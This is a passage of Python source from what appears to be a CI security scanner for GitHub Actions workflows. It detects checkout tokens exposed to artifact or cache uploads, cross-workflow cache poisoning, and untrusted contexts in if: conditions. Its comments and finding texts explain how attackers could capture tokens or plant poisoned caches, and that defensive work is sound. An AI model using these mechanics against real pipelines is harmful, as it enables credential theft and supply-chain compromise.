        return True  # ancestor of the workspace (conservative beyond one level)
    if glob_prefix is not None:
        if glob_prefix == "":
            return True
        return target == glob_prefix or target.startswith(glob_prefix + "/")
    return (rel == target or target.startswith(rel + "/")
            or rel.startswith(target + "/"))


def _entry_can_capture_runner_temp(entry: str) -> bool:
    """Whether a sink path entry can capture $RUNNER_TEMP (v6 credentials)."""
    kind, rel = _path_kind(entry)
    if kind in ("unknown", "absolute"):
        return True
    if kind == "runner_temp":
        return rel == "" or rel == ".." or rel.startswith("../")
    if kind == "home":
        # ~ is an ancestor of RUNNER_TEMP; ~/work contains _temp; deeper
        # descendants are conservatively included.
        return rel == "" or rel == "work" or rel.startswith("work/")
    # Workspace-relative: the workspace is not RUNNER_TEMP; only upwards.
    return rel == ".." or rel.startswith("../")


def _sink_capture(sink: str, step: dict, persisted: dict[Optional[str], tuple]):
    """First (checkout path, checkout info, where) a sink can capture, if any."""
    entries = _path_entries(step)
    hidden_required = sink == "artifact upload" and _upload_hidden_required(step)
    for co_rel, info in persisted.items():
        major = info[3]
        if major is None or major <= 5:
            if not entries or any(
                    _entry_can_capture(e, co_rel, hidden_required=hidden_required)
                    for e in entries):
                return co_rel, info, "workspace"
        if major is None or major >= 6:
            if not entries or any(_entry_can_capture_runner_temp(e) for e in entries):
                return co_rel, info, "runner_temp"
    return None


def _check_artifact_credential_leaks(docs: dict[str, dict]) -> list[dict]:
    """Flag checkout credentials that a later artifact upload / cache save can capture.

    Same job only, and only when the sink step comes after a checkout that
    left credentials persisted. A sink before the checkout, or in another
    job, cannot see that checkout's token. actions/checkout v5 and earlier
    keep the token in the workspace git config; v6+ keeps it in RUNNER_TEMP.
    A SHA/branch ref is unresolvable and therefore matched conservatively
    against both locations.
    """
    findings = []
    for path, doc in docs.items():
        for job_name, job_def in _iter_jobs(doc):
            # Latest checkout per workspace-relative path (None = unknown):
            # -> (step index, uses, persist reason, major version)
            persisted: dict[Optional[str], tuple[int, str, str, Optional[int]]] = {}
            for idx, step in _iter_steps(job_def):
                if _step_if_false(step):
                    continue
                uses = _as_str(step.get("uses")).strip()
                if _CHECKOUT_RE.match(uses):
                    rel = _checkout_workspace_path(step)
                    persists, why = _checkout_persists_credentials(step)
                    major, _minor = _action_ref_version(uses)
                    if persists:
                        persisted[rel] = (idx, uses, why, major)
                    else:
                        # configureAuth() calls removeAuth() first, so a
                        # later checkout at the same path clears earlier auth.
                        persisted.pop(rel, None)
                    continue
                sink = _artifact_cache_sink(step)
                if sink is None or not persisted:
                    continue
                match = _sink_capture(sink, step, persisted)
                if match is None:
                    continue
                co_rel, (co_idx, co_uses, co_why, co_major), where = match
                step_name = _as_str(step.get("name")) or uses
                path_val = _as_dict(step.get("with")).get("path")
                path_ev = (f"  path={_canonical_json(path_val)[:120]}"
                           if path_val is not None else "")
                checkout_dir = ("<unknown>" if co_rel is None else (co_rel or "."))
                if where == "runner_temp":
                    version_note = (
                        "actions/checkout v6 stores its token in "
                        "$RUNNER_TEMP/git-credentials-*.config (not the "
                        "workspace), and this sink can capture RUNNER_TEMP.")
                elif co_major is None:
                    version_note = (
                        "The checkout ref does not resolve to a major version "
                        "(SHA or branch), so both workspace and RUNNER_TEMP "
                        "credential locations are considered conservatively.")
                else:
                    version_note = (
                        f"actions/checkout v{co_major} persists the token in the "
                        "workspace git config (v6+ moved it to RUNNER_TEMP).")
                where_text = ("the workspace git config" if where == "workspace"
                              else "$RUNNER_TEMP")
                findings.append(_finding(
                    f"PW-ART-{len(findings)+1:03d}", "HIGH",
                    "artifact-integrity",
                    f"Checkout credentials exposed to {sink}: {path}::{job_name}::step[{idx}]",
                    f"Job '{job_name}' checks out at '{checkout_dir}' with actions/checkout "
                    f"while credentials stay persisted (persist-credentials: {co_why}, "
                    f"step[{co_idx}]), then step[{idx}] ('{step_name}') can capture "
                    f"workspace files ({sink}). {version_note} The token in "
                    f"{where_text} can end up inside the artifact/cache. Set "
                    "persist-credentials: false on the checkout, or upload only paths "
                    "that cannot contain git credentials.",
                    f"{path}::{job_name}::step[{idx}]",
                    f"checkout step[{co_idx}] at '{checkout_dir}' uses={co_uses} "
                    f"persist-credentials={co_why}; "
                    f"sink step[{idx}] uses={uses or '(no uses)'}{path_ev}",
                ))
    return findings




# ── cache poisoning across workflows (PW-I4) ────────────────────────────────
# A cache written by a workflow an untrusted actor can trigger lands in the
# base repository's cache scope, so a trusted workflow running on the base
# branch can restore the attacker's content. pull_request is deliberately
# absent: GitHub scopes a fork PR's cache to the PR merge ref, so a fork
# cannot write the base branch's cache. push/schedule/workflow_dispatch need
# repository write access (or run only on the default branch), so they are
# trusted writers.
_CACHE_UNTRUSTED_TRIGGERS = frozenset({
    "pull_request_target", "workflow_run", "issue_comment", "issues",
    "discussion", "discussion_comment",
})
_CACHE_RESTORE_RE = re.compile(r"^actions/cache/restore(@[^@]+)?$", re.IGNORECASE)
_SETUP_CACHE_RE = re.compile(r"^actions/setup-[a-z0-9-]+(@[^@]+)?$", re.IGNORECASE)
_CACHE_PRIVILEGED_NAME_RE = re.compile(
    r"(?:^|[^a-z0-9])(?:release|publish|deploy|deployment|production)(?:[^a-z0-9]|$)",
    re.IGNORECASE)
_CACHE_EXPR_RE = re.compile(r"\$\{\{(.*?)\}\}", re.DOTALL)
# Cache modes that make a job's default-branch cache read-only. Anything
# else (unset, write, write-only, an unresolved expression) is treated as
# write-capable -- see _effective_cache_mode.
_CACHE_MODE_READ_ONLY = frozenset({"read", "none"})
# Bounds: GitHub caps cache keys at 512 chars; every collection is capped so a
# hostile workflow file cannot amplify the pairwise writer/reader comparison.
_MAX_CACHE_KEY_CHARS = 512
_MAX_CACHE_RESTORE_KEYS = 20
_MAX_CACHE_OPS = 500
_MAX_CACHE_FINDINGS = 100


@dataclass
class _CacheOp:
    path: str
    job: str
    step_index: int
    uses: str
    key: str
    restore_keys: tuple[str, ...]
    paths: tuple[str, ...]     # with.path entries, for the cache version
    implicit: bool            # setup-* cache: key computed by the action itself
    can_write: bool
    can_read: bool
    untrusted_triggers: tuple[str, ...]
    privilege: tuple[str, ...]
    cache_mode: str           # effective cache-mode text ('' when unset)
    cache_write: bool         # whether that mode permits writes


def _push_targets_default_branch(config) -> bool:
    """Whether a push trigger can fire on main/master (or a release branch)."""
    if not isinstance(config, dict):
        return True  # bare `on: push` covers every branch
    branches = config.get("branches")
    if branches is None:
        return True  # no branch filter: the default branch is included
    entries = branches if isinstance(branches, list) else [branches]
    for entry in entries:
        text = str(entry).strip().lower()
        if text in ("main", "master", "*", "**"):
            return True
        if text.startswith(("main/", "master/", "release", "hotfix", "prod")):
            return True
    return False


def _effective_cache_mode(doc, job_def: dict) -> tuple[str, bool]:
    """(cache-mode text, write-capable) for one job; '' when unset.

    Job-level cache-mode overrides the workflow-level one. An explicit
    read/none makes the default-branch cache read-only for this job, so an
    untrusted run cannot write a poisonable entry there. Absence is treated
    as write-capable (see DECISIONS.md, PW-I4): pipewatch cannot see the
    repository's cache settings, the platform default was historically
    writable, and a scanner must not go silent because a control is not
    spelled out in the workflow. An unresolved expression is conservative
    too; only an explicit read/none suppresses.
    """
    raw = job_def.get("cache-mode")
    if raw is None:
        raw = doc.get("cache-mode")
    if raw is None:
        return "", True
    text = " ".join(str(raw).split()).lower()
    if "${{" in text:
        return text, True
    return text, text not in _CACHE_MODE_READ_ONLY


def _cache_privilege_reasons(doc, job_name: str, job_def: dict) -> tuple[str, ...]:
    """Why restoring a poisoned cache in this job is high impact.

    A release/publish/deploy job, an environment-gated job, or a trusted-ref
    workflow with write permissions can expose publishing credentials or
    production access to attacker-planted cache content.
    """
    reasons: list[str] = []
    # Job-level permissions override workflow-level ones entirely.
    perms = (job_def.get("permissions") if job_def.get("permissions") is not None
             else doc.get("permissions"))
    if perms == "write-all":
        reasons.append("write-all permissions")
    elif isinstance(perms, dict):
        scopes = _repo_write_scopes(perms)
        if scopes:
            reasons.append(f"write permissions: {','.join(scopes)}")
    if job_def.get("environment") is not None:
        reasons.append("environment-gated job")
    triggers = _get_triggers(doc)
    if "release" in triggers:
        reasons.append("release trigger")
    push = triggers.get("push")
    if isinstance(push, dict) and push.get("tags"):
        reasons.append("tag push trigger")
    elif "push" in triggers and _push_targets_default_branch(push):
        reasons.append("push to default/release branch")
    name = _as_str(doc.get("name"))
    for label in (job_name, name):
        if label and _CACHE_PRIVILEGED_NAME_RE.search(label):
            reasons.append(f"release/publish/deploy name: {label}")
            break
    return tuple(reasons)


def _cache_key_inputs(step: dict) -> tuple[str, tuple[str, ...]]:
    """(key, restore-keys) of a cache step, bounded and safely shaped."""
    with_block = _as_dict(step.get("with"))
    key = _as_str(with_block.get("key")).strip()
    if len(key) > _MAX_CACHE_KEY_CHARS:
        key = ""  # GitHub rejects it too; never let it amplify comparisons
    raw = with_block.get("restore-keys")
    entries = ([_as_str(x) for x in raw] if isinstance(raw, list)
               else _as_str(raw).splitlines())
    # Over-long entries are skipped (never truncated: a truncated key could
    # match something the real one would not).
    restore = tuple(
        e.strip() for e in entries
        if e.strip() and len(e.strip()) <= _MAX_CACHE_KEY_CHARS
    )[:_MAX_CACHE_RESTORE_KEYS]
    return key, restore


def _setup_cache_key(step: dict) -> Optional[str]:
    """Implicit cache key of a setup-* action with caching enabled.

    The real key is derived from the dependency file's hash, which is not
    statically knowable. The identity used here is the action plus the cache
    input (package manager), so only the same setup action on both sides can
    ever match -- see DECISIONS.md (PW-I4).
    """
    uses = _as_str(step.get("uses")).strip()
    if not _SETUP_CACHE_RE.match(uses):
        return None
    raw = _as_dict(step.get("with")).get("cache")
    if raw is None or raw is False:
        return None
    if isinstance(raw, str):
        text = " ".join(raw.split())
        if not text or text.lower() == "false":
            return None
        value = text
    elif raw is True:
        value = ""
    else:
        value = str(raw)
    action = uses.split("@", 1)[0].lower()
    return f"setup-cache:{action}:{value}"


def _cache_ops_for_step(path: str, job: str, idx: int, step: dict,
                        untrusted: tuple[str, ...],
                        privilege: tuple[str, ...],
                        cache_mode: str, cache_write: bool) -> list[_CacheOp]:
    """Cache read/write operations of one step ([] when it is not a cache step)."""
    uses = _as_str(step.get("uses")).strip()
    ops: list[_CacheOp] = []
    key, restore = _cache_key_inputs(step)
    paths = tuple(_path_entries(step))
    can_write = can_read = False
    implicit = False
    if _CACHE_SAVE_RE.match(uses):
        can_write = True
    elif _CACHE_RESTORE_RE.match(uses):
        can_read = True
    elif _CACHE_RE.match(uses):
        # actions/cache restores in its main step and saves in its post step;
        # lookup-only turns it into a pure restore.
        can_read = True
        can_write = not _input_true(_as_dict(step.get("with")).get("lookup-only"))
    else:
        implicit_key = _setup_cache_key(step)
        if implicit_key is None:
            return []
        return [_CacheOp(
            path=path, job=job, step_index=idx, uses=uses, key=implicit_key,
            restore_keys=(), paths=paths, implicit=True,
            can_write=True, can_read=True, untrusted_triggers=untrusted,
            privilege=privilege, cache_mode=cache_mode, cache_write=cache_write)]
    if not key:
        return []  # a cache step without a usable key cannot match anything
    ops.append(_CacheOp(
        path=path, job=job, step_index=idx, uses=uses, key=key,
        restore_keys=restore, paths=paths, implicit=implicit,
        can_write=can_write, can_read=can_read, untrusted_triggers=untrusted,
        privilege=privilege, cache_mode=cache_mode, cache_write=cache_write))
    return ops


def _cache_expr_normalize(text: str) -> str:
    """Canonical key text: literals verbatim, ${{ ... }} whitespace-collapsed.

    Contexts are not lowercased and hash inputs are not rewritten: differing
    expression text means "cannot prove they are the same" and never matches.
    """
    def repl(m: "re.Match") -> str:
        return "${{" + " ".join(m.group(1).split()) + "}}"
    return _CACHE_EXPR_RE.sub(repl, text.strip())


def _cache_prefix_of(short: str, long: str) -> bool:
    """short is a usable prefix of long (cache restore-key semantics)."""
    if not short or not long:
        return False
    if short == long:
        return True
    if not long.startswith(short):
        return False
    # A cut inside ${{ ... }} is not a meaningful key prefix.
    return short.rfind("${{") <= short.rfind("}}")


def _cache_path_identity(op: _CacheOp) -> Optional[frozenset[str]]:
    """Static identity of the cache path set, or None when not fully static.

    actions/cache derives a cache version from the paths (and the compression
    tool), so entries with the same key but different paths cannot restore
    each other. Only compared when both sides are fully static; any expression
    that _path_kind cannot classify leaves the identity unknown (conservative:
    the keys are still matched).
    """
    if not op.paths:
        return None
    out = set()
    for entry in op.paths:
        kind, rel = _path_kind(entry)
        if kind == "unknown":
            return None
        if kind == "workspace":
            kind = "relative"  # the workspace root is the job's working directory
        out.add(f"{kind}:{rel}")
    return frozenset(out)


def _cache_match(writer: _CacheOp, reader: _CacheOp) -> list[str]:
    """Ways the reader can restore the writer's entry ([] when it cannot)."""
    writer_paths = _cache_path_identity(writer)
    reader_paths = _cache_path_identity(reader)
    if (writer_paths is not None and reader_paths is not None
            and writer_paths.isdisjoint(reader_paths)):
        return []  # different path-derived cache version: no restore
    reasons: list[str] = []
    if writer.implicit or reader.implicit:
        if writer.implicit and reader.implicit and writer.key == reader.key:
            reasons.append("implicit setup-cache key")
        return reasons
    wk = _cache_expr_normalize(writer.key)
    rk = _cache_expr_normalize(reader.key)
    if wk == rk:
        reasons.append("exact key")
    elif _cache_prefix_of(rk, wk):
        # A restore tries the exact key, then cached keys that START WITH the
        # requested key; the reverse (writer's key shorter) is not restorable.
        reasons.append("key prefix")
    for restore in reader.restore_keys:
        if _cache_prefix_of(_cache_expr_normalize(restore), wk):
            reasons.append(f"restore-key '{restore[:80]}'")
    return reasons


def _check_cache_poisoning(docs: dict[str, dict]) -> list[dict]:
    """Flag caches written by untrusted-trigger workflows and restored by a
    privileged one (release/publish/deploy, environment-gated, or a trusted
    ref with write permissions).

    Cross-workflow is the primary case; a write and a read in the same
    workflow are also reported when the read runs after the write (or in
    another job). One finding per (writer step, reader step), with every
    matching key/restore-key reason merged into its evidence.
    """
    ops: list[_CacheOp] = []
    truncated = False
    for path in sorted(docs):
        doc = docs[path]
        triggers = _get_triggers(doc)
        untrusted = tuple(sorted(
            t for t in triggers if t in _CACHE_UNTRUSTED_TRIGGERS))
        for job_name, job_def in _iter_jobs(doc):
            privilege = _cache_privilege_reasons(doc, job_name, job_def)
            cache_mode, cache_write = _effective_cache_mode(doc, job_def)
            for idx, step in _iter_steps(job_def):
                if _step_if_false(step):
                    continue
                ops.extend(_cache_ops_for_step(
                    path, job_name, idx, step, untrusted, privilege,
                    cache_mode, cache_write))
                if len(ops) >= _MAX_CACHE_OPS:
                    truncated = True
                    break
            if len(ops) >= _MAX_CACHE_OPS:
                break
        if len(ops) >= _MAX_CACHE_OPS:
            break

    writers = [o for o in ops
               if o.can_write and o.untrusted_triggers and o.cache_write]
    readers = [o for o in ops if o.can_read and o.privilege]
    pairs: dict[tuple, dict] = {}
    for writer in writers:
        for reader in readers:
            if (writer.path == reader.path and writer.job == reader.job
                    and reader.step_index <= writer.step_index):
                continue  # the read runs before the write: nothing to poison
            reasons = _cache_match(writer, reader)
            if not reasons:
                continue
            ident = (reader.path, reader.job, reader.step_index,
                     writer.path, writer.job, writer.step_index)
            entry = pairs.get(ident)
            if entry is None:
                pairs[ident] = {"writer": writer, "reader": reader,
                                "reasons": set(reasons)}
            else:
                entry["reasons"].update(reasons)

    ordered = sorted(
        pairs.values(),
        key=lambda e: (e["reader"].path, e["reader"].job, e["reader"].step_index,
                       e["writer"].path, e["writer"].job, e["writer"].step_index,
                       tuple(sorted(e["reasons"]))))
    findings: list[dict] = []
    for i, entry in enumerate(ordered[:_MAX_CACHE_FINDINGS], 1):
        writer, reader = entry["writer"], entry["reader"]
        reasons = sorted(entry["reasons"])
        untrusted = ", ".join(writer.untrusted_triggers)
        privileged = "; ".join(reader.privilege)
        restore_ev = (f"  reader-restore-keys={list(reader.restore_keys)[:10]}"
                      if reader.restore_keys else "")
        mode_ev = (f"  cache-mode={writer.cache_mode}"
                   if writer.cache_mode else "")
        findings.append(_finding(
            f"PW-CACHE-{i:03d}", "HIGH", "artifact-integrity",
            f"Cache poisoning: {writer.path}::{writer.job} can poison "
            f"{reader.path}::{reader.job}",
            f"'{writer.path}' job '{writer.job}' step[{writer.step_index}] writes cache "
            f"key '{writer.key}' while triggered by untrusted input ({untrusted}). "
            f"'{reader.path}' job '{reader.job}' step[{reader.step_index}] restores the "
            f"same cache (match: {', '.join(reasons)}) and is privileged ({privileged}). "
            "Caches written from these triggers live in the base repository's cache "
            "scope, so a fork PR or commenter can plant files that the privileged job "
            "then trusts and executes. Use a distinct key namespace per trust level, "
            "or drop cache restore from privileged jobs.",
            f"{reader.path}::{reader.job}::step[{reader.step_index}]",
            f"shared key='{writer.key[:200]}'  match={reasons}  "
            f"writer={writer.path}::{writer.job}::step[{writer.step_index}] "
            f"uses={writer.uses}  "
            f"reader={reader.path}::{reader.job}::step[{reader.step_index}] "
            f"uses={reader.uses}  untrusted={untrusted}  "
            f"privileged=[{privileged}]{mode_ev}{restore_ev}",
        ))
    if len(ordered) > _MAX_CACHE_FINDINGS:
        findings[-1]["evidence"] += (
            f"  (finding cap {_MAX_CACHE_FINDINGS} reached: "
            f"{len(ordered) - _MAX_CACHE_FINDINGS} more pair(s) not reported)")
    if truncated:
        gap = _finding(
            "PW-CACHE-000", "INFO", "coverage-gap",
            "Cache-poisoning analysis truncated",
            f"More than {_MAX_CACHE_OPS} cache operations were found; only the first "
            f"{_MAX_CACHE_OPS} (workflow files in path order) were analyzed. A "
            "cache-poisoning pair beyond that bound may be unreported -- treat this "
            "as reduced visibility, not a clean result.",
            "", f"cap={_MAX_CACHE_OPS}",
        )
        gap["non_scored"] = True
        findings.append(gap)
    return findings


# ── unsound if: conditions (PW-I6) ──────────────────────────────────────────

# Context namespaces a condition cannot trust: the event payload is shaped by
# whoever triggered the run, head_ref is the fork branch name, ref_name is a
# branch/tag name, and inputs come from the dispatcher or calling workflow.
_UNTRUSTED_CONDITION_PREFIXES = (
    "github.event", "github.head_ref", "github.ref_name", "inputs",
)
# Condition operators, longest first so `>=` is never read as `>`.
_CONDITION_OPERATORS = ("&&", "||", "==", "!=", ">=", "<=", ">", "<", "!")
# Precedence inside a condition: comparisons bind tighter than &&, which
# binds tighter than || (all left-associative).
_BOOL_PREC = {"||": 1, "&&": 2, "==": 3, "!=": 3, ">": 3, "<": 3,
              ">=": 3, "<=": 3}
_SUBSTRING_FUNCS = frozenset({"contains", "startswith", "endswith"})
_SUBSTRING_NAMES = {"contains": "contains", "startswith": "startsWith",
                    "endswith": "endsWith"}
_MAX_CONDITION_CHARS = 4096
_MAX_CONDITION_FINDINGS = 100
_MAX_CONTEXT_TOKEN_CHARS = 200
_MAX_CONDITION_TEXT_CHARS = 1200
_MAX_LABEL_CHARS = 120
# One bracket-access component with a literal key: ['name'] / ["name"].
_BRACKET_KEY_RE = re.compile(r"\[\s*(['\"])([A-Za-z0-9_-]{1,200})\1\s*\]")
_LITERAL_OPERAND_RE = re.compile(
    r"^(?:'(?:[^']|'')*'|\"(?:[^\"\\]|\\.)*\"|true|false|null|-?\d+(?:\.\d+)?)$",
    re.IGNORECASE | re.DOTALL)
_STATUS_FUNCS = frozenset({"always", "cancelled", "success", "failure"})
_STATUS_CALL_RE = re.compile(
    r"\b(always|failure|success|cancelled)\s*\(\s*\)", re.IGNORECASE)
_NUMBER_RE = re.compile(r"-?(?:\d+(?:\.\d+)?|\.\d+)")


def _skip_quoted(text: str, i: int) -> int:
    """Index just past the quoted string starting at ``i`` (or len(text)).

    GitHub expression strings are single-quoted with ``''`` as the escape;
    double quotes are accepted too and use backslash escapes. One forward
    pass, so every caller stays linear on hostile scalars.
    """
    quote = text[i]
    i += 1
    n = len(text)
    while i < n:
        if text[i] == quote:
            if quote == "'" and i + 1 < n and text[i + 1] == "'":
                i += 2
                continue
            return i + 1
        if text[i] == "\\" and quote == '"':
            i += 2
            continue
        i += 1
    return n


def _unquoted_spans(text: str):
    """(start, end) spans of ``text`` outside quoted strings."""
    if "'" not in text and '"' not in text:
        yield 0, len(text)
        return
    i, n = 0, len(text)
    start = 0
    while i < n:
        if text[i] in ("'", '"'):
            if start < i:
                yield start, i
            i = _skip_quoted(text, i)
            start = i
        else:
            i += 1
    if start < n:
        yield start, n


def _normalize_context_access(expr: str) -> str:
    """Rewrite bracket/spaced access into the dotted context spelling.

    ``github['head_ref']``, ``github [ 'head_ref' ]`` and
    ``github . head_ref`` all become ``github.head_ref``. Bracket and dot
    access are equivalent in GitHub expressions; whether its parser accepts
    whitespace around ``.``/``[`` is unverified, so this only ever affects
    matching, never evaluation. Quote-aware and linear: quoted strings are
    copied verbatim, so a bracket inside a string literal is never rewritten.
    """
    if not isinstance(expr, str) or ("[" not in expr and "." not in expr):
        return expr if isinstance(expr, str) else ""
    out: list[str] = []
    i, n = 0, len(expr)
    while i < n:
        ch = expr[i]
        if ch in ("'", '"'):
            j = _skip_quoted(expr, i)
            out.append(expr[i:j])
            i = j
            continue
        if ch.isspace():
            j = i
            while j < n and expr[j].isspace():
                j += 1
            prev = out[-1][-1] if out and out[-1] else ""
            nxt = expr[j] if j < n else ""
            if prev in ".[" or nxt in ".[]":
                i = j  # whitespace is not part of a context access
                continue
            out.append(expr[i:j])
            i = j
            continue
        if ch == "[":
            m = _BRACKET_KEY_RE.match(expr, i)
            if m:
                out.append("." + m.group(2))
                i = m.end()
                continue
        out.append(ch)
        i += 1
    return "".join(out)


def _untrusted_condition_contexts(expr: str) -> list[str]:
    """Attacker-influenced context tokens read by a condition expression.

    Same namespaces as the workflow-level untrusted inputs (PW-09): the event
    payload, head_ref (fork branch name), ref_name (branch/tag) and inputs.
    Bracket and dot access are normalized first (``github['head_ref']`` ==
    ``github.head_ref``, the same equivalence the needs-output matching uses),
    then a quote-aware substring scan with boundaries; tokens are length-capped.
    """
    if not isinstance(expr, str) or not expr:
        return []
    text = _normalize_context_access(expr)
    low = text.lower()
    found: list[str] = []
    seen: set[str] = set()
    for seg_start, seg_end in _unquoted_spans(text):
        segment = low[seg_start:seg_end]
        for prefix in _UNTRUSTED_CONDITION_PREFIXES:
            start = 0
            while True:
                rel = segment.find(prefix, start)
                if rel < 0:
                    break
                start = rel + len(prefix)
                i = seg_start + rel
                if i > 0 and (low[i - 1].isalnum() or low[i - 1] in "_.-"):
                    continue  # part of a longer identifier: notgithub.event
                end = i + len(prefix)
                if end < seg_end and (low[end].isalnum() or low[end] == "_"):
                    continue  # github.event_name is not the event payload
                while (end < seg_end and end - i < _MAX_CONTEXT_TOKEN_CHARS
                       and low[end] not in " \t\r\n(),<>=!&|:"):
                    end += 1
                token = text[i:end]
                if token not in seen:
                    seen.add(token)
                    found.append(token)
    return found


def _iter_condition_calls(expr: str):
    """Yield ``(name_lower, args_text, name_start)`` for every function call.

    One quote-aware pass with a stack, so nested calls are all reported and a
    hostile unclosed scalar costs one pass, not a rescan per call.
    """
    stack: list[tuple[str, int, int]] = []  # (name, open paren, name start)
    i, n = 0, len(expr)
    while i < n:
        ch = expr[i]
        if ch in ("'", '"'):
            i = _skip_quoted(expr, i)
            continue
        if ch.isalpha() or ch == "_":
            j = i
            while j < n and (expr[j].isalnum() or expr[j] == "_"):
                j += 1
            name = expr[i:j].lower()
            k = j
            while k < n and expr[k].isspace():
                k += 1
            if k < n and expr[k] == "(":
                stack.append((name, k, i))
                i = k + 1
                continue
            i = j
            continue
        if ch == "(":
            stack.append(("", i, i))
        elif ch == ")" and stack:
            name, open_idx, name_start = stack.pop()
            if name:
                yield name, expr[open_idx + 1:i], name_start
        i += 1


def _condition_operands(expr: str) -> list[tuple[str, str, int]]:
    """Split a condition into ``(chunk, operator_after, paren_depth)`` pieces.

    Quote-aware, so ``==`` or ``&&`` inside a string literal is not an
    operator. Parentheses are kept in the chunks but tracked in the depth of
    the following operator (a ternary grouped as ``(a && b) || c`` is not the
    precedence bug).
    """
    parts: list[tuple[str, str, int]] = []
    depth = 0
    start = 0
    i, n = 0, len(expr)
    while i < n:
        ch = expr[i]
        if ch in ("'", '"'):
            i = _skip_quoted(expr, i)
            continue
        if ch == "(":
            depth += 1
            i += 1
            continue
        if ch == ")":
            depth = max(0, depth - 1)
            i += 1
            continue
        op = next((o for o in _CONDITION_OPERATORS if expr.startswith(o, i)), "")
        if op:
            parts.append((expr[start:i], op, depth))
            i += len(op)
            start = i
            continue
        i += 1
    parts.append((expr[start:], "", depth))
    return parts


def _condition_levels(expr: str) -> list[list[tuple[str, str]]]:
    """Operator sequences per paren nesting level, outermost sequence last.

    Each parenthesized group is one opaque operand at its outer level (its
    full text) and is parsed as its own sequence inside, so a group's
    trailing operand stays attached to the operator that opened it:
    ``(a && b || c)`` keeps ``c`` as ``||``'s right operand instead of
    losing it to the outer level. Quote-aware, iterative and linear.
    """
    completed: list[list[tuple[str, str]]] = []
    stack: list[tuple[list[tuple[str, str]], list[str]]] = [([], [])]
    opens: list[int] = []
    i, n = 0, len(expr)
    while i < n:
        ch = expr[i]
        if ch in ("'", '"'):
            j = _skip_quoted(expr, i)
            stack[-1][1].append(expr[i:j])
            i = j
            continue
        if ch == "(":
            opens.append(i)
            stack.append(([], []))
            i += 1
            continue
        if ch == ")":
            if len(stack) > 1:
                seq, buf = stack.pop()
                seq.append(("".join(buf), ""))
                completed.append(seq)
                stack[-1][1].append(expr[opens.pop():i + 1])
            else:
                stack[-1][1].append(ch)
            i += 1
            continue
        op = next((o for o in _CONDITION_OPERATORS if expr.startswith(o, i)), "")
        if op:
            seq, buf = stack[-1]
            seq.append(("".join(buf), op))
            stack[-1] = (seq, [])
            i += len(op)
            continue
        stack[-1][1].append(ch)
        i += 1
    while stack:
        seq, buf = stack.pop()
        seq.append(("".join(buf), ""))
        completed.append(seq)
    return completed


def _clip(text, limit: int = _MAX_LABEL_CHARS) -> str:
    """Bound a label for evidence/location text."""
    text = str(text)
    return text if len(text) <= limit else text[:limit - 1] + "…"


def _build_expr_tree(seq: list[tuple[str, str]]) -> tuple:
    """Boolean/comparison tree of one depth level, by operator precedence.

    ``&&`` binds tighter than ``||`` and comparisons tighter than both,
    left-associative; ``!`` is a prefix on the next operand. The chunk
    before a prefix ``!`` is not an operand of its own, so it is skipped.
    """
    operands: list[tuple] = []
    ops: list[str] = []
    pending_not = 0

    def reduce_once() -> None:
        op = ops.pop()
        right = operands.pop() if operands else ("leaf", "")
        left = operands.pop() if operands else ("leaf", "")
        operands.append((op, left, right))

    for chunk, op in seq:
        if op == "!":
            pending_not += 1
            continue
        node: tuple = ("leaf", chunk)
        while pending_not:
            node = ("not", node)
            pending_not -= 1
        operands.append(node)
        if op in _BOOL_PREC:
            while ops and _BOOL_PREC[ops[-1]] >= _BOOL_PREC[op]:
                reduce_once()
            ops.append(op)
    while ops:
        reduce_once()
    return operands[-1] if operands else ("leaf", "")


def _tree_children(node: tuple) -> tuple:
    kind = node[0]
    if kind == "leaf":
        return ()
    if kind == "not":
        return (node[1],)
    return (node[1], node[2])


def _tree_has_ternary(node: tuple) -> bool:
    """A ``||`` whose left operand is a ``&&`` -- the real ternary bug.

    Iterative: a hostile ``a && && && ...`` chain builds a left-deep tree
    thousands of levels deep, which a recursive walk would not survive.
    """
    stack = [node]
    while stack:
        n = stack.pop()
        if n[0] == "||" and n[1][0] == "&&":
            return True
        stack.extend(_tree_children(n))
    return False


def _tree_literals_only(node: tuple) -> bool:
    """Iterative: every leaf is a literal (see _tree_has_ternary for why)."""
    stack = [node]
    while stack:
        n = stack.pop()
        if n[0] == "leaf":
            if not _is_literal_operand(n[1]):
                return False
        else:
            stack.extend(_tree_children(n))
    return True


def _iter_ternary_nodes(node: tuple):
    """Yield ``(middle, fallback)`` of every ``cond && a || b`` node."""
    stack = [node]
    while stack:
        n = stack.pop()
        if n[0] == "||" and n[1][0] == "&&":
            yield n[1][2], n[2]
        stack.extend(_tree_children(n))


def _tree_leaf_texts(node: tuple) -> list[str]:
    out: list[str] = []
    stack = [node]
    while stack:
        n = stack.pop()
        if n[0] == "leaf":
            out.append(n[1])
        else:
            stack.extend(_tree_children(n))
    return out


def _is_literal_operand(text: str) -> bool:
    return bool(_LITERAL_OPERAND_RE.match(_strip_outer_parens(text)))


def _ternary_nodes(levels: list[list[tuple[str, str]]]):
    """(middle, fallback) tree nodes for every real ternary association."""
    for seq in levels:
        yield from _iter_ternary_nodes(_build_expr_tree(seq))


def _ternary_bug(levels: list[list[tuple[str, str]]]) -> bool:
    """True only for the actual ``cond && a || b`` association.

    ``a || b && c || d`` parses as ``(a || (b && c)) || d`` -- the ``&&`` is
    not the left operand of the final ``||`` -- and an all-literal
    expression cannot select a different runtime value, so neither is
    flagged. Each paren level is a separate sequence (see
    _condition_levels), so fully parenthesized ternaries are still seen.
    """
    for seq in levels:
        root = _build_expr_tree(seq)
        if not _tree_literals_only(root) and _tree_has_ternary(root):
            return True
    return False


def _ternary_selected_text(levels: list[list[tuple[str, str]]]) -> str:
    """Leaf text of the middle and fallback operands of every ternary node."""
    texts: list[str] = []
    for middle, fallback in _ternary_nodes(levels):
        texts.extend(_tree_leaf_texts(middle))
        texts.extend(_tree_leaf_texts(fallback))
    return " ".join(texts)


def _strip_outer_parens(text: str) -> str:
    """Strip parentheses that wrap the whole text, in one linear pass.

    Matching pairs are indexed once with a quote-aware stack, then the
    outermost pairs are consumed from the outside in -- repeated
    rescanning would be quadratic on deeply nested input.
    """
    text = text.strip()
    match: dict[int, int] = {}
    stack: list[int] = []
    i, n = 0, len(text)
    while i < n:
        ch = text[i]
        if ch in ("'", '"'):
            i = _skip_quoted(text, i)
            continue
        if ch == "(":
            stack.append(i)
        elif ch == ")" and stack:
            match[stack.pop()] = i
        i += 1
    start, end = 0, n
    while start < end and text[start] == "(" and match.get(start) == end - 1:
        start += 1
        end -= 1
    return text[start:end].strip()


def _normalize_status_calls(text: str) -> str:
    """``always ( )`` -> ``always()`` so spaced spellings classify the same."""
    return _STATUS_CALL_RE.sub(lambda m: m.group(1).lower() + "()", text)


